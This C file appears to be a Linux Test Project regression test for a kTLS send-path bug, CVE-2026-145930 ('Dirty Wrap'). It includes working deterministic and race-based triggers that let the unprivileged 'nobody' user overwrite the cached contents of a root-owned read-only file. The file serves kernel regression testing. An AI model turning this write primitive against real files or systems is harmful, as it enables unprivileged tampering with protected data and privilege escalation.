// SPDX-License-Identifier: GPL-2.0-or-later
/*
 * Copyright (c) 2026 Avinesh Kumar <avinesh.kumar@suse.com>
 */

/*\
 * CVE-2026-145930
 *
 * Test for Dirty Wrap, a page cache corruption in the software kTLS send
 * path. A TLS record is built from a ring of scatter-gather entries. Entries
 * added by :manpage:`splice(2)` point directly at pages the caller may only
 * read, for example page cache pages of a read-only file.
 *
 * :manpage:`send(2)` clones space from the record's encryption buffer into
 * the ring before copying. ``sk_msg_clone()`` grows the last entry instead
 * of adding a new one when the cloned range is contiguous with it. The copy
 * starts at the record's copy cursor, which the splice path left on an empty
 * slot, so the payload wraps around the ring and is written into the first
 * entry: the spliced file page.
 *
 * The test reproduces the write with a private root-owned read-only file and
 * checks whether its page cache content changed. Root is needed only to
 * create the target file; the corruption is triggered as the ``nobody`` user.
 *
 * Introduced in v4.20 by d829e9c4112b ("tls: convert to generic sk_msg
 * interface") and fixed in v7.4-rc6 by 80a141905909 ("tls: set the copy
 * cursor before cloning plaintext").
 *
 * The deterministic trigger needs ``splice_to_socket()``, which appeared in
 * v6.5. On older kernels :manpage:`splice(2)` feeds the pipe page by page
 * through ``sendpage`` and the record may be closed at the end of the
 * splice, so the test also has a race trigger that builds the same ring
 * layout with a plain :manpage:`send(2)`. A runtime probe of the record-open
 * behaviour picks the trigger, so kernels that differ from either model
 * still work.
 *
 * [Algorithm]
 *
 * - Create a file filled with a known pattern, flush it with
 *   :manpage:`fsync(2)` so the page is clean, then make it mode 0444. The
 *   clean page is important: the bug does not mark it dirty, so it can
 *   never be written back to disk.
 * - Probe whether :manpage:`splice(2)` with ``SPLICE_F_MORE`` keeps a kTLS
 *   record open by inspecting the first TLS record header.
 * - Drop to the ``nobody`` user and reopen the file read-only.
 * - If the record stays open, splice the first bytes of the file into a kTLS
 *   record with ``SPLICE_F_MORE``, splice exactly the AEAD tag size from a
 *   socket pair, and send the payload with ``MSG_MORE``.
 * - Otherwise, race a helper thread's :manpage:`send(2)` against a splice of
 *   the same shape: the helper opens the record with one ``MSG_MORE`` byte,
 *   the main thread queues the file page, ``16 - len`` filler bytes and one
 *   byte of a user page in a pipe, then splices them while the helper sends
 *   ``len + 1`` bytes with ``MSG_MORE``, so that the send can land between
 *   the two page feeds.
 * - Flush the record, drain the socket and read the file back. Any
 *   difference from the original pattern means the kernel is vulnerable.
 *
 * The race can lose even on a vulnerable kernel, and on kernels older than
 * v6.5 a lost race cannot be told apart from a fixed one, so a race run
 * without a hit passes after a fixed runtime and only mentions the remaining
 * uncertainty as a debug message.
 */

#include <netinet/in.h>
#include <pthread.h>
#include <pwd.h>
#include <sched.h>
#include <sys/types.h>
#include <unistd.h>

#include "tst_test.h"
#include "tst_net.h"
#include "tst_safe_prw.h"
#include "tst_safe_pthread.h"
#include "lapi/splice.h"
#include "lapi/tcp.h"
#include "lapi/vmsplice.h"

#ifdef HAVE_LINUX_TLS_H

#include <linux/tls.h>

#define TEST_FILE	"dirtywrap"
#define FILE_SIZE	4096
#define FIRST_LEN	64
#define FILLER_LEN	TLS_CIPHER_AES_GCM_128_TAG_SIZE
#define PATTERN		0xa5
#define PAYLOAD		0x41
#define MAX_ATTEMPTS	16
#define TLS_HEADER_LEN	5
#define RACE_MAX_LEN	(FILLER_LEN - 1)
#define RACE_RUNTIME	60
#define RACE_DUMMY	0x90

enum {
	STEP_IDLE = 0,
	STEP_OPEN,
	STEP_OPENED,
	STEP_SEND,
	STEP_SENT,
};

/*
 * The zero key material is irrelevant: the record is corrupted on purpose
 * and never decrypted.
 */
static struct tls12_crypto_info_aes_gcm_128 crypto_info = {
	.info = {
		.version = TLS_1_2_VERSION,
		.cipher_type = TLS_CIPHER_AES_GCM_128,
	},
};

static int file_fd = -1;
static int tls_fd = -1;
static int pipe_fd[2] = {-1, -1};
static int pair_fd[2] = {-1, -1};

static int race_mode;
static pthread_t helper_thread;
static int helper_started;
static tst_atomic_t helper_step;
static tst_atomic_t helper_ready;
static tst_atomic_t helper_stop;
static int helper_send_error;
static unsigned char helper_payload[RACE_MAX_LEN + 1];
static size_t helper_payload_len;
static int main_cpu = -1;
static int helper_cpu = -1;

static void close_fds(void)
{
	if (tls_fd != -1)
		SAFE_CLOSE(tls_fd);

	if (pipe_fd[0] != -1)
		SAFE_CLOSE(pipe_fd[0]);

	if (pipe_fd[1] != -1)
		SAFE_CLOSE(pipe_fd[1]);

	if (pair_fd[0] != -1)
		SAFE_CLOSE(pair_fd[0]);

	if (pair_fd[1] != -1)
		SAFE_CLOSE(pair_fd[1]);
}

static int create_tls_socket(void)
{
	struct sockaddr_in addr;
	socklen_t addrlen = sizeof(addr);
	int fd;

	fd = SAFE_SOCKET(AF_INET, SOCK_STREAM, 0);

	tst_init_sockaddr_inet(&addr, "127.0.0.1", 0);
	SAFE_BIND(fd, (struct sockaddr *)&addr, sizeof(addr));
	SAFE_GETSOCKNAME(fd, (struct sockaddr *)&addr, &addrlen);
	SAFE_CONNECT(fd, (struct sockaddr *)&addr, sizeof(addr));

	if (setsockopt(fd, SOL_TCP, TCP_ULP, "tls", sizeof("tls") - 1) == -1) {
		if (errno == ENOENT)
			tst_brk(TCONF | TERRNO,
				"kTLS is not available, is the tls module loaded?");

		tst_brk(TBROK | TERRNO, "setsockopt(TCP_ULP, tls) failed");
	}

	SAFE_SETSOCKOPT(fd, SOL_TLS, TLS_TX, &crypto_info,
			sizeof(crypto_info));

	return fd;
}

/*
 * Verify that splice(..., SPLICE_F_MORE) keeps a kTLS record open. The first
 * TLS record starts with the spliced bytes only if the splice closed the
 * record, and also contains the later send() payload if it stayed open.
 */
static void select_trigger(void)
{
	unsigned char header[TLS_HEADER_LEN];
	unsigned char buf[FIRST_LEN];
	size_t record_len;

	tls_fd = create_tls_socket();
	SAFE_PIPE(pipe_fd);

	memset(buf, 'P', sizeof(buf));
	SAFE_WRITE(SAFE_WRITE_ALL, pipe_fd[1], buf, sizeof(buf));
	SAFE_SPLICE(pipe_fd[0], NULL, tls_fd, NULL, sizeof(buf),
		    SPLICE_F_MORE);
	SAFE_SEND(1, tls_fd, buf, sizeof(buf), MSG_MORE);
	SAFE_SEND(1, tls_fd, "Z", 1, 0);

	SAFE_RECV(TLS_HEADER_LEN, tls_fd, header, sizeof(header),
		  MSG_WAITALL);

	record_len = ((size_t)header[TLS_HEADER_LEN - 2] << 8) |
		     header[TLS_HEADER_LEN - 1];

	close_fds();

	if (record_len <= sizeof(buf) + TLS_CIPHER_AES_GCM_128_IV_SIZE +
			 TLS_CIPHER_AES_GCM_128_TAG_SIZE) {
		tst_res(TINFO,
			"splice() closes the kTLS record, using the race trigger");
		race_mode = 1;
	}
}

static int check_file(void)
{
	unsigned char orig[FILE_SIZE];
	unsigned char readback[FILE_SIZE];
	size_t pos;

	memset(orig, PATTERN, sizeof(orig));
	SAFE_PREAD(1, file_fd, readback, sizeof(readback), 0);

	if (!memcmp(readback, orig, sizeof(orig)))
		return 0;

	for (pos = 0; pos < sizeof(orig); pos++) {
		if (readback[pos] != orig[pos])
			break;
	}

	tst_res(TFAIL,
		"page cache of read-only file modified at offset %zu (CVE-2026-145930)",
		pos);

	return 1;
}

static void do_attack(size_t len)
{
	unsigned char payload[FILE_SIZE];
	char filler[FILLER_LEN];
	loff_t off = 0;

	tls_fd = create_tls_socket();
	SAFE_PIPE(pipe_fd);
	SAFE_SOCKETPAIR(AF_UNIX, SOCK_STREAM, 0, pair_fd);

	SAFE_SPLICE(file_fd, &off, pipe_fd[1], NULL, len, 0);
	SAFE_SPLICE(pipe_fd[0], NULL, tls_fd, NULL, len, SPLICE_F_MORE);

	/*
	 * The 16 bytes are allocated right after the record's encryption
	 * buffer, so the buffer cloned by send() starts right after them.
	 * The length must be the AEAD tag size for the copy cursor to skip
	 * exactly to the cloned buffer.
	 */
	memset(filler, 'C', sizeof(filler));
	SAFE_SEND(1, pair_fd[0], filler, sizeof(filler), 0);
	SAFE_SPLICE(pair_fd[1], NULL, pipe_fd[1], NULL, sizeof(filler), 0);
	SAFE_SPLICE(pipe_fd[0], NULL, tls_fd, NULL, sizeof(filler),
		    SPLICE_F_MORE);

	memset(payload, PAYLOAD, sizeof(payload));
	SAFE_SEND(1, tls_fd, payload, len, MSG_MORE);
	SAFE_SEND(1, tls_fd, "Z", 1, 0);

	close_fds();
}

static int pick_cpus(void)
{
	cpu_set_t set;
	int cpu;
	int found = 0;

	CPU_ZERO(&set);

	if (sched_getaffinity(0, sizeof(set), &set) < 0)
		return -1;

	for (cpu = 0; cpu < CPU_SETSIZE && found < 2; cpu++) {
		if (!CPU_ISSET(cpu, &set))
			continue;

		if (!found)
			main_cpu = cpu;
		else
			helper_cpu = cpu;

		found++;
	}

	return found == 2 ? 0 : -1;
}

static void helper_send(const void *buf, size_t len)
{
	ssize_t ret;

	do {
		ret = send(tls_fd, buf, len, MSG_MORE);
	} while (ret == -1 && errno == EINTR);

	if (ret == -1)
		helper_send_error = errno;
	else if ((size_t)ret != len)
		helper_send_error = -1;
}

static void *race_sender(void *arg)
{
	(void)arg;

	tst_atomic_store(1, &helper_ready);

	for (;;) {
		/*
		 * A flag separate from the step, so that a STEP_SENT or
		 * STEP_OPENED store can never overwrite the stop request
		 * published by cleanup().
		 */
		if (tst_atomic_load(&helper_stop))
			return NULL;

		switch (tst_atomic_load(&helper_step)) {
		case STEP_OPEN:
			helper_send(helper_payload, 1);
			tst_atomic_store(STEP_OPENED, &helper_step);
			break;
		case STEP_SEND:
			helper_send(helper_payload, helper_payload_len);
			tst_atomic_store(STEP_SENT, &helper_step);
			break;
		default:
			sched_yield();
			break;
		}
	}
}

static void wait_helper(int step)
{
	while (tst_atomic_load(&helper_step) != step)
		sched_yield();

	if (!helper_send_error)
		return;

	if (helper_send_error == ENOSPC || helper_send_error < 0) {
		helper_send_error = 0;
		return;
	}

	tst_brk(TBROK, "helper thread send() failed: %s",
		strerror(helper_send_error));
}

static void drain_tls_socket(void)
{
	unsigned char buf[4096];
	ssize_t ret;

	for (;;) {
		ret = recv(tls_fd, buf, sizeof(buf), MSG_DONTWAIT);

		if (ret > 0)
			continue;

		if (ret == -1 && errno == EINTR)
			continue;

		break;
	}

	if (ret == -1 && errno != EAGAIN && errno != EWOULDBLOCK)
		tst_brk(TBROK | TERRNO, "recv() failed");
}

/*
 * One race attempt. The file page, the filler page and the user page are fed
 * to the record from a single splice, while the helper sends into the same
 * record. len + 1 payload bytes are sent so that the wrap consumes the first
 * one-byte slot before reaching the file page.
 */
static void race_attempt(size_t len)
{
	unsigned char filler[FILLER_LEN];
	unsigned char gadget = 0;
	struct iovec iov;
	size_t filler_len = FILLER_LEN - len;
	loff_t off = 0;

	memset(filler, 'C', sizeof(filler));
	helper_payload_len = len + 1;

	tst_atomic_store(STEP_OPEN, &helper_step);
	wait_helper(STEP_OPENED);

	/*
	 * Splicing the filler into the pipe copies it into a page fragment of
	 * this thread. The file feed of the splice below then allocates the
	 * record's next encryption buffer right after that data, which is what
	 * lets the helper's clone coalesce with the filler entry.
	 */
	SAFE_SEND(1, pair_fd[0], filler, filler_len, 0);
	SAFE_SPLICE(file_fd, &off, pipe_fd[1], NULL, len, 0);
	SAFE_SPLICE(pair_fd[1], NULL, pipe_fd[1], NULL, filler_len, 0);

	iov.iov_base = &gadget;
	iov.iov_len = 1;

	if (vmsplice(pipe_fd[1], &iov, 1, 0) != 1)
		tst_brk(TBROK | TERRNO, "vmsplice() failed");

	/*
	 * The helper's send must win the record lock between the feed of the
	 * filler page and the feed of the user page.
	 */
	tst_atomic_store(STEP_SEND, &helper_step);
	SAFE_SPLICE(pipe_fd[0], NULL, tls_fd, NULL,
		    len + filler_len + 1, 0);
	wait_helper(STEP_SENT);
	tst_atomic_store(STEP_IDLE, &helper_step);

	SAFE_SEND(1, tls_fd, "Z", 1, 0);
	drain_tls_socket();
}

static void run_race(void)
{
	unsigned int attempts = 0;

	while (tst_remaining_runtime()) {
		race_attempt(1 + attempts % RACE_MAX_LEN);

		if (check_file())
			return;

		attempts++;
	}

	tst_res(TPASS, "page cache was not modified");
	tst_res(TDEBUG, "raced %u attempts, the race may have been lost",
		attempts);
}

static void run(void)
{
	size_t i;

	if (race_mode) {
		run_race();
		return;
	}

	for (i = 0; i < MAX_ATTEMPTS; i++) {
		do_attack(FIRST_LEN + 32 * i);

		if (check_file())
			return;
	}

	tst_res(TPASS, "page cache was not modified");
}

static void setup_race(void)
{
	size_t i;
	int picked;

	tls_fd = create_tls_socket();
	SAFE_PIPE(pipe_fd);
	SAFE_SOCKETPAIR(AF_UNIX, SOCK_STREAM, 0, pair_fd);

	helper_payload[0] = RACE_DUMMY;
	for (i = 1; i < sizeof(helper_payload); i++)
		helper_payload[i] = PAYLOAD;

	helper_send_error = 0;
	tst_atomic_store(STEP_IDLE, &helper_step);
	tst_atomic_store(0, &helper_ready);
	tst_atomic_store(0, &helper_stop);

	picked = !pick_cpus();

	if (picked) {
		/*
		 * A new thread inherits the affinity mask of its creator, so
		 * bind to the helper's CPU before creating it and switch back
		 * afterwards.
		 */
		tst_bind_to_cpu(helper_cpu);
		tst_res(TINFO, "racing the helper thread on CPU %d",
			helper_cpu);
	}

	SAFE_PTHREAD_CREATE(&helper_thread, NULL, race_sender, NULL);
	helper_started = 1;

	if (picked)
		tst_bind_to_cpu(main_cpu);

	while (!tst_atomic_load(&helper_ready))
		sched_yield();
}

static void setup(void)
{
	struct passwd *pw;
	unsigned char buf[FILE_SIZE];
	int fd;

	pw = SAFE_GETPWNAM("nobody");

	fd = SAFE_OPEN(TEST_FILE, O_RDWR | O_CREAT | O_TRUNC, 0444);
	memset(buf, PATTERN, sizeof(buf));
	SAFE_WRITE(SAFE_WRITE_ALL, fd, buf, sizeof(buf));
	SAFE_FSYNC(fd);
	SAFE_CLOSE(fd);
	SAFE_CHMOD(TEST_FILE, 0444);

	select_trigger();

	SAFE_SETGID(pw->pw_gid);
	SAFE_SETUID(pw->pw_uid);

	file_fd = SAFE_OPEN(TEST_FILE, O_RDONLY);

	if (race_mode)
		setup_race();
}

static void cleanup(void)
{
	if (helper_started) {
		tst_atomic_store(1, &helper_stop);
		SAFE_PTHREAD_JOIN(helper_thread, NULL);
		helper_started = 0;
	}

	close_fds();

	if (file_fd != -1)
		SAFE_CLOSE(file_fd);
}

static struct tst_test test = {
	.setup = setup,
	.cleanup = cleanup,
	.test_all = run,
	.needs_root = 1,
	.needs_tmpdir = 1,
	.needs_kconfigs = (const char *[]) {
		"CONFIG_TLS",
		NULL
	},
	.runtime = RACE_RUNTIME,
	.tags = (const struct tst_tag[]) {
		{"linux-git", "80a141905909ae1f46938180e7fb8c7291363c9a"},
		{"CVE", "2026-145930"},
		{}
	},
};

#else

TST_TEST_TCONF("linux/tls.h is missing");

#endif
